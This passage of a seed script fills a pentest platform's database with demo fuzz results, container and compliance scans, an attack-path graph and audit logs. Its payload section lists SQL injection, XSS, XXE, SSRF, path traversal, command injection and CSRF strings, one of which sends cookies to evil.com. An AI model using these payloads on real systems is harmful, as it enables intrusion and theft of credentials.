    db.fuzzResult.create({ data: { sessionId: 'fuzz-session-002', payload: 'sleep(10)', position: 'sort', statusCode: 200, size: 0, words: 0, time: 10234, isInteresting: true, reason: 'Time-based injection detected' } }),
  ]);
  console.log('   ✅ Created fuzz results');

  // Create Container Scans
  console.log('🐳 Creating container scans...');
  await Promise.all([
    db.containerScan.create({ data: { containerId: 'a1b2c3d4e5f6', imageName: 'web-app:production-v1.2', findings: JSON.stringify([{severity:'HIGH',package:'openssl',version:'1.1.1k',cve:'CVE-2023-0464'},{severity:'MEDIUM',package:'libcurl',version:'7.83.0',cve:'CVE-2023-23916'}]), riskScore: 72, isPrivileged: true, capabilities: JSON.stringify(['SYS_ADMIN','NET_RAW']) } }),
    db.containerScan.create({ data: { containerId: 'f6e5d4c3b2a1', imageName: 'api-gateway:latest', findings: JSON.stringify([{severity:'CRITICAL',package:'node',version:'16.18.0',cve:'CVE-2023-23936'}]), riskScore: 85, isPrivileged: false, capabilities: JSON.stringify([]) } }),
    db.containerScan.create({ data: { containerId: 'z9y8x7w6v5u4', imageName: 'database-migrator:stable', findings: JSON.stringify([]), riskScore: 15, isPrivileged: true, capabilities: JSON.stringify(['ALL']) } }),
  ]);
  console.log('   ✅ Created container scans');

  // Create Compliance Results
  console.log('📊 Creating compliance results...');
  const complianceScanId = scans[2].id;
  await Promise.all([
    db.complianceResult.create({ data: { scanId: complianceScanId, framework: 'OWASP_ASVS', control: 'V2.1 Authentication', status: 'FAIL', score: 45, evidence: 'Password complexity not enforced', remediation: 'Implement password policy with MFA' } }),
    db.complianceResult.create({ data: { scanId: complianceScanId, framework: 'OWASP_ASVS', control: 'V5.2 Input Validation', status: 'FAIL', score: 30, evidence: 'Multiple injection vulnerabilities found', remediation: 'Implement centralized input validation middleware' } }),
    db.complianceResult.create({ data: { scanId: complianceScanId, framework: 'OWASP_ASVS', control: 'V8.2 Data Protection', status: 'PASS', score: 85, evidence: 'Encryption at rest configured', remediation: '' } }),
    db.complianceResult.create({ data: { scanId: complianceScanId, framework: 'PCI_DSS', control: 'Requirement 1: Firewall', status: 'PASS', score: 90, evidence: 'Network segmentation implemented', remediation: '' } }),
    db.complianceResult.create({ data: { scanId: complianceScanId, framework: 'PCI_DSS', control: 'Requirement 3: Data Storage', status: 'FAIL', score: 35, evidence: 'Cardholder data in logs', remediation: 'Implement P2PE, mask PAN in logs' } }),
    db.complianceResult.create({ data: { scanId: complianceScanId, framework: 'PCI_DSS', control: 'Requirement 6: Secure Systems', status: 'FAIL', score: 40, evidence: 'Outdated software, missing patches', remediation: 'Establish patch management process' } }),
    db.complianceResult.create({ data: { scanId: complianceScanId, framework: 'NIST_800_53', control: 'AC-2 Access Control', status: 'PASS', score: 80, evidence: 'RBAC implemented', remediation: '' } }),
    db.complianceResult.create({ data: { scanId: complianceScanId, framework: 'NIST_800_53', control: 'SI-2 Flaw Remediation', status: 'FAIL', score: 25, evidence: 'Critical vulnerabilities older than 30 days', remediation: 'Establish SLA for critical vuln remediation' } }),
    db.complianceResult.create({ data: { scanId: complianceScanId, framework: 'CIS_BENCHMARK', control: 'Section 1: Initial Hardening', status: 'FAIL', score: 55, evidence: 'Default passwords, unnecessary services', remediation: 'Apply CIS hardening guidelines' } }),
    db.complianceResult.create({ data: { scanId: complianceScanId, framework: 'CIS_BENCHMARK', control: 'Section 2: SSH Configuration', status: 'PASS', score: 95, evidence: 'Key-only auth, Protocol 2 only', remediation: '' } }),
  ]);
  console.log('   ✅ Created compliance results');

  // Create Attack Path Nodes & Edges
  console.log('🗺️ Creating attack path graph...');
  const nodes = [];
  for (let i = 0; i < Math.min(6, assets.length); i++) {
    const node = await db.attackPathNode.create({
      data: {
        assetId: assets[i].id,
        nodeType: ['WEB_APPLICATION','WEB_SERVER','API_GATEWAY','APPLICATION_SERVER','DATABASE_SERVER','DOMAIN_CONTROLLER'][i],
        label: [assets[i].hostname?.split('.')[0] || `Asset-${i}`][0],
        riskScore: [6.5, 8.2, 7.0, 9.1, 8.8, 7.5][i],
        services: JSON.stringify([{port:80+Math.floor(Math.random()*9000),service:'https'}]),
        vulnerabilities: JSON.stringify([{type:['xss_stored','path_traversal','ssrf','rce_spring4shell','sqli_auth_bypass','anonymous_ldap'][i],severity:['high','high','high','critical','critical','medium'][i]}]),
        position: { x: 150 + (i % 3) * 300, y: 100 + Math.floor(i / 3) * 250 },
      }
    });
    nodes.push(node);
  }

  // Create edges between nodes
  if (nodes.length >= 2) {
    for (let i = 0; i < nodes.length - 1; i++) {
      await db.attackPathEdge.create({
        data: {
          sourceId: nodes[i].id,
          targetId: nodes[i + 1].id,
          edgeType: ['initial_access','service_exploit','lateral_movement','privilege_escalation','credential_theft'][i] || 'data_exfiltration',
          label: ['XSS → Session Hijack','LFI → API Keys','SSRF → Internal','RCE → DB Access','Hash Extraction'][i] || 'DC Sync Attack',
          exploitability: [0.8, 0.75, 0.7, 0.85, 0.65][i] || 0.9,
          description: `Attack path step ${i + 1}`,
        }
      });
    }
  }
  console.log(`   ✅ Created attack graph with ${nodes.length} nodes`);

  // Create Payloads
  console.log('💣 Creating payloads...');
  await Promise.all([
    db.payload.create({ data: { name: 'SQL Injection - Union Based', category: 'sqli', payload: "' UNION SELECT NULL,username,password,NULL FROM users--", severity: 'CRITICAL', verified: true } }),
    db.payload.create({ data: { name: 'SQL Injection - Error Based', category: 'sqli', payload: "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT VERSION())))--", severity: 'CRITICAL', verified: true } }),
    db.payload.create({ data: { name: 'XSS - Reflected', category: 'xss', payload: '<img src=x onerror=alert(document.cookie)>', severity: 'HIGH', verified: true } }),
    db.payload.create({ data: { name: 'XSS - Stored', category: 'xss', payload: '<svg onload=fetch("https://evil.com/?c="+document.cookie)>', severity: 'HIGH', verified: true } }),
    db.payload.create({ data: { name: 'SSRF - Cloud Metadata', category: 'ssrf', payload: 'http://169.254.169.254/latest/meta-data/', severity: 'HIGH', verified: true } }),
    db.payload.create({ data: { name: 'Command Injection', category: 'cmdi', payload: '; cat /etc/passwd #', severity: 'CRITICAL', verified: true } }),
    db.payload.create({ data: { name: 'XXE - File Read', category: 'xxe', payload: '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>', severity: 'HIGH', verified: true } }),
    db.payload.create({ data: { name: 'Path Traversal', category: 'path_traversal', payload: '../../../../../../etc/passwd%00', severity: 'HIGH', verified: true } }),
    db.payload.create({ data: { name: 'CSRF - State Change', category: 'csrf', payload: '<form action="https://target.com/change-password" method="POST"><input name="password" value="hacked"></form><script>document.forms[0].submit()</script>', severity: 'MEDIUM', verified: true } }),
  ]);
  console.log('   ✅ Created payloads');

  // Create Audit Logs
  console.log('📝 Creating audit logs...');
  await Promise.all([
    db.auditLog.create({ data: { action: 'SCAN_START', resourceType: 'SCAN', severity: 'INFO', category: 'SCANNING', success: true, details: '{"scanName":"Full Network Assessment"}', timestamp: new Date(Date.now() - 86400000), ipAddress: '192.168.1.100' } }),
    db.auditLog.create({ data: { action: 'VULN_DISCOVERED', resourceType: 'VULNERABILITY', severity: 'CRITICAL', category: 'DETECTION', success: true, details: '{"title":"Log4Shell RCE","cvss":10}', timestamp: new Date(Date.now() - 72000000), ipAddress: '192.168.1.10' } }),
    db.auditLog.create({ data: { action: 'TOOL_EXECUTE', resourceType: 'TOOL', resourceId: 'sqli-scanner', severity: 'INFO', category: 'TOOL', success: true, details: '{"target":"192.168.1.10","payloads":512}', timestamp: new Date(Date.now() - 43200000), ipAddress: '192.168.1.20' } }),
    db.auditLog.create({ data: { action: 'AUTH_ATTEMPT', resourceType: 'USER', resourceId: 'user-001', severity: 'WARNING', category: 'AUTHENTICATION', success: false, details: '{"ip":"203.0.113.99","attempts":15}', timestamp: new Date(Date.now() - 28800000), ipAddress: '203.0.113.99' } }),
    db.auditLog.create({ data: { action: 'REPORT_GENERATED', resourceType: 'REPORT', severity: 'INFO', category: 'REPORTING', success: true, details: '{"format":"PDF","pages":47}', timestamp: new Date(Date.now() - 14400000), ipAddress: '192.168.1.100' } }),
    db.auditLog.create({ data: { action: 'ALERT_TRIGGERED', resourceType: 'ALERT', resourceId: 'alert-001', severity: 'CRITICAL', category: 'MONITORING', success: true, details: '{"rule":"Critical_Vuln_Detected","count":3}', timestamp: new Date(Date.now() - 3600000), ipAddress: '10.0.0.1' } }),
    db.auditLog.create({ data: { action: 'SCAN_COMPLETE', resourceType: 'SCAN', severity: 'INFO', category: 'SCANNING', success: true, details: '{"scanName":"Web App Pentest","duration":"12h 45m","vulnsFound":23}', timestamp: new Date(Date.now() - 1800000), ipAddress: '192.168.1.20' } }),
    db.auditLog.create({ data: { action: 'REMEDIATION_UPDATE', resourceType: 'VULNERABILITY', severity: 'INFO', category: 'REMEDIATION', success: true, details: '{"vulnId":"VULN-001","status":"IN_PROGRESS"}', timestamp: new Date(Date.now() - 900000), ipAddress: '192.168.1.100' } }),
  ]);
  console.log('   ✅ Created audit logs');

  // Summary
  console.log('\n╔══════════════════════════════════════════════════════════════╗');
  console.log('║           ✅ PROFESSIONAL TEST DATA LOADED!                ║');
  console.log('╠══════════════════════════════════════════════════════════════╣');
  console.log(`║  🖥️  Target Assets:       ${String(assets.length).padStart(4)}                               ║`);
  console.log(`║  🔌 Services Found:      ${String(services.length).padStart(4)}                               ║`);
  console.log(`║  🔴 Vulnerabilities:     ${String(vulns.length).padStart(4)}                               ║`);
  console.log(`║  📋 Scan History:        ${String(scans.length).padStart(4)}                               ║`);
  console.log(`║  💾 Total Records:       ${String(15 + services.length + vulns.length + scans.length).padStart(4)}                              ║`);
  console.log('╠══════════════════════════════════════════════════════════════╣');
  console.log('║     Platform ready for PRODUCTION DEMO!                   ║');
  console.log('╚══════════════════════════════════════════════════════════════╝');
}

main()
  .catch((e) => { console.error(e); process.exit(1); })
  .finally(async () => { await db.$disconnect(); });
